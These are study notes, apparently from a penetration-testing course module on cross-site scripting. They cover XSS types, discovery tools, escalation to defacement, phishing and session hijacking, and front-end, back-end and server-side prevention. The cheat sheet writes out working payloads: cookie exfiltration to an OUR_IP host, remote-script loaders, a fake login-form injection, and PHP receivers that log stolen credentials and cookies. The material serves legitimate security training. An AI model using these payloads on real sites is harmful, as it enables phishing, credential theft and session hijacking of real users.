---
title: "Cross-Site Scripting (XSS)"
description: "CPTS field notes for HTB Academy module 19, Cross-Site Scripting (XSS): condensed concepts, exact commands and a cheat sheet."
---

## Overview
Covers Cross-Site Scripting end-to-end: what XSS is and why its risk (low direct impact + high probability = medium risk) still matters, the three classic types (Stored, Reflected, DOM-based) each demonstrated against a worked To-Do-list app, manual and automated discovery (XSStrike), escalating from harmless proof-of-concept to real attacks (website defacing, phishing/credential theft, Blind XSS detection, session hijacking/cookie theft), and a full front-end + back-end prevention section. Closes with a skills assessment chaining discovery -> payload crafting -> session hijacking to capture a flag.

## Key Concepts
- **What XSS is**: a vulnerability where unsanitized user input lets an attacker "write" and execute arbitrary JavaScript in another user's browser, on the vulnerable site's own origin. Purely client-side: doesn't directly compromise the back-end server, and can't execute system-wide code or escape the browser's JS engine/sandbox on its own (though it CAN be chained with a browser binary exploit, e.g. a Chrome V8 heap overflow, to break out of the sandbox).
- **Risk framing**: low direct impact + very high probability (XSS is extremely common across web apps) = medium overall risk: worth taking seriously and proactively hunting for. Real-world examples: the 2005 Samy Worm (stored XSS on MySpace, >1M infected profiles in a day), the 2014 Twitter TweetDeck self-retweeting XSS (38,000+ retweets in under 2 minutes, forced a temporary shutdown), and XSS bugs even in Google Search (2019) and the Apache.org website (actively exploited to steal passwords).
- **Three XSS types**:
  - **Stored (Persistent)**: payload is saved server-side (e.g., a To-Do item, comment, profile field) and re-served to every user who later views that content; most critical since it needs no victim-specific link and isn't easily removed (requires DB cleanup). Confirmed by refreshing the page and seeing the payload re-fire.
  - **Reflected (Non-Persistent)**: payload is sent as part of a request (classically a GET parameter) and echoed back unsanitized in the immediate response (e.g., an error message: `Task '<payload>' could not be added.`); doesn't persist across refreshes, so delivery requires sending the victim a crafted URL (found via the browser's Network tab, GET params appear directly in the URL).
  - **DOM-based**: entirely client-side; input is read from a *Source* (e.g. a URL fragment after `#`, which never reaches the server) and unsafely written to a *Sink* (a DOM-writing JS/jQuery function) with no round-trip to the back-end at all. Confirmed via the Network tab showing NO request fired, and via viewing the *rendered* DOM (`Ctrl+Shift+C`, Web Inspector) rather than the static page source (`Ctrl+U`), since the payload is injected after the initial page load.
- **Source & Sink**: the *Source* is the JS object/parameter that carries attacker-controlled input (URL param, `document.URL`, an input field); the *Sink* is the function that writes it into the DOM. Common dangerous sinks: `document.write()`, `DOM.innerHTML`, `DOM.outerHTML`; jQuery sinks: `add()`, `after()`, `append()`, `html()`, `prepend()`, `before()`, `replaceWith()`, etc. If the sink writes raw/unescaped input, the page is vulnerable.
- **Why `<script>` tags sometimes don't fire**: assigning to `innerHTML` deliberately does NOT execute embedded `<script>` tags (a built-in browser security behavior): so DOM-based XSS into an `innerHTML` sink needs an event-handler-based payload instead, e.g. `<img src="" onerror=alert(window.origin)>` (an empty/broken image src always fails to load, firing `onerror` without ever needing a `<script>` tag).
- **Why `alert(window.origin)` specifically, not `alert(1)`**: many modern apps embed forms in cross-domain iframes: if that's the case, a vulnerable embedded form might not actually belong to the main site. Showing `window.origin` in the alert reveals exactly which origin executed the payload, confirming which form (main site vs iframe) is truly vulnerable. Some browsers also block `alert()` in certain contexts; fallback PoC payloads: `<plaintext>` (stops HTML rendering, shows everything after it as raw text) and `<script>print()</script>` (pops the browser's native print dialog, rarely blocked).
- **XSS discovery: automated**: full scanners (Nessus, Burp Pro, ZAP) run both *passive* scans (review client-side code for DOM-sink issues) and *active* scans (inject payloads and diff the response). Open-source options: XSStrike, BruteXSS, XSSer. XSStrike (`git clone` + `pip install -r requirements.txt` + `python xsstrike.py -u "<url-with-param>"`) checks for DOM issues, detects WAF presence, analyzes reflections, generates thousands of candidate payloads, and reports an efficiency/confidence score per finding; but any automated hit still needs manual verification.
- **XSS discovery: manual**: huge public payload lists exist (PayloadsAllTheThings, Payload-Box) but most won't work out of the box against any given target, since they're written for specific injection contexts (after a quote, inside an attribute, bypassing a specific filter) and vectors (`<script>`, `<img>`, CSS). Injection isn't limited to visible form fields; HTTP headers like `Cookie` or `User-Agent` are also valid vectors if their values get displayed anywhere. The most reliable (but advanced/out-of-scope-for-this-module) method is full code review of both front-end and back-end handling of the input, all the way to the browser.
- **Defacing**: a common Stored-XSS attack where hacker groups visibly alter a page to claim credit (e.g. the 2018 UK NHS website defacement): significant reputational/financial impact for the victim org. Four HTML elements typically used: `document.body.style.background` (color), `document.body.background` (image), `document.title` (page title), and an `innerHTML` sink (page text/body). A full defacement payload often chains several of these, minified HTML included, into one `<script>` block; injected payloads append to the end of existing source, so later page elements may still show through unless explicitly removed too.
- **Phishing**: inject a fake login form via `document.write()` (works around the `innerHTML`-blocks-`<script>` issue since `document.write` itself is the sink and doesn't need a nested script tag to render a `<form>`) with its `action` pointing at the attacker's IP; then clean up: remove the legitimate original form/field via `document.getElementById('<id>').remove()` (id found via the Page Inspector Picker, `Ctrl+Shift+C`) and comment out any leftover original markup with a trailing `<!--`. Submitted credentials arrive as GET params on the attacker's listener; a bare `nc` listener can't complete the HTTP exchange properly (victim sees "Unable to connect," raising suspicion), so a small PHP script that logs credentials to a file and then redirects the victim back to the real page (so they believe login succeeded) is the practical setup.
- **Blind XSS**: occurs when the injected payload only renders on a page the attacker can't see (e.g. an admin-only panel reviewing submitted contact-form/review/support-ticket data, or even a `User-Agent` header logged somewhere). Can't confirm visually with `alert()`, so detection relies on a payload that makes an outbound HTTP callback to attacker infrastructure: critically, naming the *remote script path* after the specific input field being tested (e.g. `<script src=http://OUR_IP/username></script>`) lets the attacker identify which field is vulnerable purely from which path gets requested on their listener. Try a battery of known injection-context payloads (quote-breakout variants, `javascript:` URIs, raw `XMLHttpRequest`, jQuery `$.getScript`) from PayloadsAllTheThings across each field; low-value fields like strictly-validated emails or hashed passwords can usually be skipped. Blind XSS has a notably higher success rate against DOM-based XSS, since source access there is directly readable client-side.
- **Session Hijacking (cookie theft)**: once code execution is confirmed, exfiltrate `document.cookie` to attacker infrastructure: `new Image().src='http://OUR_IP/index.php?c='+document.cookie` is preferred over `document.location=...` because it just silently adds an invisible image request rather than visibly navigating the victim away (less suspicious). A PHP receiver script splits multi-cookie strings on `;`, URL-decodes each, and appends `victim IP | cookie value` lines to a log file; supports catching many victims' cookies over time in one clean file. The stolen cookie is then manually set in the victim browser context via Firefox's Storage panel (`Shift+F9` -> `+` -> Name/Value from the stolen `name=value` pair) to directly hijack their logged-in session without ever knowing their password.
- **Prevention: front-end**: input *validation* (regex-based format checks, e.g. email format, rejecting submission client-side) and input *sanitization* (escaping special characters before they can be interpreted as markup/code); the DOMPurify library (`DOMPurify.sanitize(dirty)`) is the standard JS sanitization tool. Never feed raw user input directly into `<script>`, `<style>`, HTML tag/attribute values, or HTML comments, and avoid writing raw user input into dangerous sinks (`innerHTML`/`outerHTML`/`document.write()`/`document.writeln()`/`document.domain`, or jQuery's `html()`/`append()`/`prepend()`/`after()`/`before()`/`replaceWith()`/etc.); since front-end validation alone is trivially bypassed via a crafted raw HTTP request, it's a UX nicety, not a real security control.
- **Prevention: back-end**: input validation must be re-implemented server-side regardless of front-end checks (e.g. PHP's `filter_var($input, FILTER_VALIDATE_EMAIL)`); input sanitization via language-specific libraries (PHP's `addslashes()` escapes special characters; Node's `DOMPurify` works server-side too); and critically, **output encoding**: converting special characters to their HTML entities on display (PHP's `htmlspecialchars()`/`htmlentities()`, e.g. `<` -> `&lt;`; Node's `html-entities` library) so even unescaped-looking input renders safely as text rather than executing as markup.
- **Prevention: server configuration**: HTTPS sitewide; `X-Content-Type-Options: nosniff`; a restrictive `Content-Security-Policy` (e.g. `script-src 'self'` to allow only locally-hosted scripts); `HttpOnly` + `Secure` cookie flags (blocks JavaScript from reading the cookie via `document.cookie` entirely, and forces HTTPS-only transport); directly defeats the cookie-theft technique covered earlier in the module; a properly configured WAF adds another detection/rejection layer; some frameworks (e.g. ASP.NET) include built-in XSS protections by default.

## Tools & Commands
Official module cheatsheet plus commands demonstrated across all sections:

### Basic XSS payloads (proof of concept)

```
<script>alert(window.origin)</script>                                                 # confirms exact origin executing (important w/ cross-domain iframes)
<plaintext>                                                                             # fallback if alert() is blocked -- halts HTML rendering from that point
<script>print()</script>                                                                # fallback -- pops native print dialog, rarely blocked
<img src="" onerror=alert(window.origin)>                                              # HTML-event-based payload (bypasses innerHTML blocking <script> execution)
```

### Page defacement (demonstrating impact)

```
<script>document.body.style.background = "#141d2b"</script>                           # change background color
<script>document.body.background = "https://www.hackthebox.eu/images/logo-htb.svg"</script>   # change background image
<script>document.title = 'HackTheBox Academy'</script>                                 # change page title
<script>document.getElementsByTagName('body')[0].innerHTML = 'text'</script>           # overwrite the entire page body
<script>document.getElementById('urlform').remove();</script>                          # remove a specific HTML element (e.g. the legit form, during phishing cleanup)
$("#todo").html('New Text');                                                           # jQuery equivalent for text replacement (requires jQuery already loaded on the page)
```

### Phishing -- fake login form injection

```
document.write('<h3>Please login to continue</h3><form action=http://OUR_IP><input type="username" name="username" placeholder="Username"><input type="password" name="password" placeholder="Password"><input type="submit" name="submit" value="Login"></form>');document.getElementById('urlform').remove();
# append a trailing <!-- after the payload to comment out any leftover original HTML
```

### Remote script loading / Blind XSS detection (name the path after the field being tested)

```
<script src="http://OUR_IP/script.js"></script>                                        # load and execute a remote script
<script src=http://OUR_IP/username></script>                                           # Blind XSS: if OUR_IP/username gets hit, the username field is vulnerable
'><script src=http://OUR_IP></script>                                                  # quote-breakout variant
"><script src=http://OUR_IP></script>                                                  # double-quote-breakout variant
javascript:eval('var a=document.createElement(\'script\');a.src=\'http://OUR_IP\';document.body.appendChild(a)')   # javascript: URI variant
<script>function b(){eval(this.responseText)};a=new XMLHttpRequest();a.addEventListener("load", b);a.open("GET", "//OUR_IP");a.send();</script>   # raw XHR variant
<script>$.getScript("http://OUR_IP")</script>                                          # jQuery variant
```

### Session hijacking / cookie theft

```
document.location='http://OUR_IP/index.php?c='+document.cookie;                       # exfiltrate cookie via navigation (visibly redirects victim -- more suspicious)
new Image().src='http://OUR_IP/index.php?c='+document.cookie;                          # exfiltrate cookie via invisible image request (preferred, stealthier)
```

### Payload delivery infrastructure

```
sudo nc -lvnp 80                                                                        # listener to catch exfiltrated data (e.g. cookies) -- can't complete real HTTP exchange cleanly
sudo php -S 0.0.0.0:80                                                                  # quick PHP web server to host a remote script / log requests properly
```

### PHP credential/cookie logging receivers

```
# Phishing credential logger (index.php):
#   if (isset($_GET['username']) && isset($_GET['password'])) {
#       fputs(fopen("creds.txt","a+"), "Username: {$_GET['username']} | Password: {$_GET['password']}\n");
#       header("Location: http://SERVER_IP/phishing/index.php"); exit();
#   }
# Cookie theft logger (index.php):
#   if (isset($_GET['c'])) {
#       foreach (explode(";", $_GET['c']) as $value) {
#           fputs(fopen("cookies.txt","a+"), "Victim IP: {$_SERVER['REMOTE_ADDR']} | Cookie: " . urldecode($value) . "\n");
#       }
#   }
```

### Automated discovery

```
git clone https://github.com/s0md3v/XSStrike.git && cd XSStrike && pip install -r requirements.txt
python xsstrike.py -u "http://SERVER_IP:PORT/index.php?task=test"                       # run XSStrike against a parameterized URL
```

### Prevention (defender-side code patterns)

```
/^(([^<>()[\]\\.,;:\s@\"]+(\.[^<>()[\]\\.,;:\s@\"]+)*)|(\".+\"))@(...)$/                 # front-end email format validation regex example
DOMPurify.sanitize(dirty)                                                                # front-end/back-end (Node) JS sanitization
filter_var($_GET['email'], FILTER_VALIDATE_EMAIL)                                        # back-end (PHP) input validation
addslashes($_GET['email'])                                                              # back-end (PHP) input sanitization (escape special chars)
htmlentities($_GET['email']); / htmlspecialchars(...)                                    # back-end (PHP) output encoding, e.g. < -> &lt;
```

## Enumeration
Finding injectable parameters/fields (reflected in the page, stored and displayed elsewhere, or purely DOM-processed) is the discovery phase: try basic payloads in every input (not just visible form fields; headers like `Cookie`/`User-Agent` count too), check the browser's Network tab to classify Reflected (HTTP request fires with the payload) vs DOM-based (no request fires, hash-fragment param), and check both the static page source (`Ctrl+U`) and the live rendered DOM (`Ctrl+Shift+C`) since DOM XSS payloads never appear in the former.

## Exploitation / Technique Walkthrough
1. Identify an input reflected, stored, or DOM-processed into the page without proper escaping; classify its type via the Network tab and source/rendered-DOM inspection.
2. Confirm execution with a harmless payload (`alert(window.origin)`, or `<plaintext>`/`print()` as fallbacks if alerts are blocked); for DOM sinks that block `<script>` (e.g. `innerHTML`), switch to an event-handler payload like `<img src="" onerror=...>`.
3. Escalate to real impact: defacement (background/title/body overwrite) for proof-of-impact/reputational demonstration; `document.write()`-based fake login form injection + cleanup (`remove()` the original element, `<!--` to comment out leftovers) for phishing; `document.cookie` exfiltration via `new Image().src=...` + a PHP receiver for session hijacking.
4. If the vulnerable page isn't directly visible (Blind XSS, e.g. admin-only review panels), detect it by naming a remote-script callback path after each candidate field and watching which path gets hit on your listener.
5. Manually set a stolen cookie in the browser's Storage panel (`Shift+F9`) to hijack the victim's session without needing their password.
6. Use XSStrike (or similar) for faster automated coverage across many parameters before manual payload crafting.

## Privilege Escalation Notes
Not directly applicable: XSS is a client-side/browser-session attack; stolen session cookies grant application-level privilege (e.g., admin panel access) rather than OS-level privesc, but can be a critical pivot point in a larger engagement (e.g. hijacking an admin's session to reach further functionality).

## Cheat Sheet / Quick Reference
- `alert(window.origin)` over `alert(1)`: confirms the exact origin executing, important when cross-domain iframes are in play.
- `<img src=x onerror=...>` when plain `<script>` doesn't fire (common after `innerHTML` assignment, which deliberately won't execute embedded script tags).
- `document.write()` is the standard sink for injecting a fake login form, since it IS the sink (no nested `<script>` needed to render HTML).
- Name Blind-XSS remote-script callback paths after the field under test (`/username`, `/email`, etc.) to identify exactly which field is vulnerable from your listener logs alone.
- `new Image().src=...` for cookie exfiltration beats `document.location=...`: stealthier, no visible navigation.
- A bare `nc` listener can catch the exfiltrated data but can't complete a clean HTTP exchange (visible "can't reach" error to the victim); a tiny PHP script logging + redirecting is the production-quality version.
- `HttpOnly` cookies can't be read via `document.cookie`: check for that flag if cookie theft fails; it's itself worth flagging as a defense in a report.
- Stored XSS >> Reflected/DOM XSS in real impact, since no victim interaction/link-click is needed and it persists for every future visitor.

## Related HTB Machines / Labs
- Module's own Skills Assessment: security-blog pentest scenario: find a vulnerable input, craft a working payload, and use session-hijacking technique to steal a victim's cookie containing the flag.

## Gotchas & Lessons Learned
- A payload that works via direct URL testing may get mangled/encoded differently once it passes through a real form submission vs a raw browser address bar: always verify the actual delivered payload, not just the crafted one.
- Public payload lists mostly fail out-of-the-box against any specific target since they're written for particular injection contexts/filter-bypasses: expect to adapt, not copy-paste blindly.
- Injected payloads append to the end of existing page source; a defacement/phishing payload may need explicit cleanup (`remove()`, trailing `<!--`) to actually hide the original content rather than just appending on top of it.
- `innerHTML` deliberately refuses to execute embedded `<script>` tags: don't waste time debugging a "broken" script-tag payload against an `innerHTML` sink; switch to an event-handler-based payload instead.
- `HttpOnly` cookies can't be read via `document.cookie`: if cookie theft fails, check whether the session cookie has that flag set before assuming the XSS itself failed.
